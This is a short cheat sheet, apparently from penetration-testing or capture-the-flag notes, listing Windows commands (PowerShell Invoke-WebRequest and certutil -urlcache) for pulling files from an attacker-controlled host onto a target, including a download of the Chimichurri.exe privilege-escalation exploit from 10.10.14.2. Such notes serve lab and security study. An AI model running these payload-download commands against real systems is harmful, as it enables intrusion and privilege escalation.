
## PowerShell

```powershell
powershell -command Invoke-WebRequest -Uri http://<LHOST>:<LPORT>/<FILE> -Outfile C:\\temp\\<FILE>
```

```powershell
iwr -uri http://lhost/file -Outfile file
```

## cmd

```cmd
certutil -urlcache -split -f "http://<LHOST>/<FILE>" <FILE>
```


```bash
certutil -urlcache -f http://10.10.14.2:8000/Chimichurri.exe exploit.exe
```
![image](https://github.com/user-attachments/assets/0e89cadd-d41c-471d-9dae-8fc0d7a61cde)

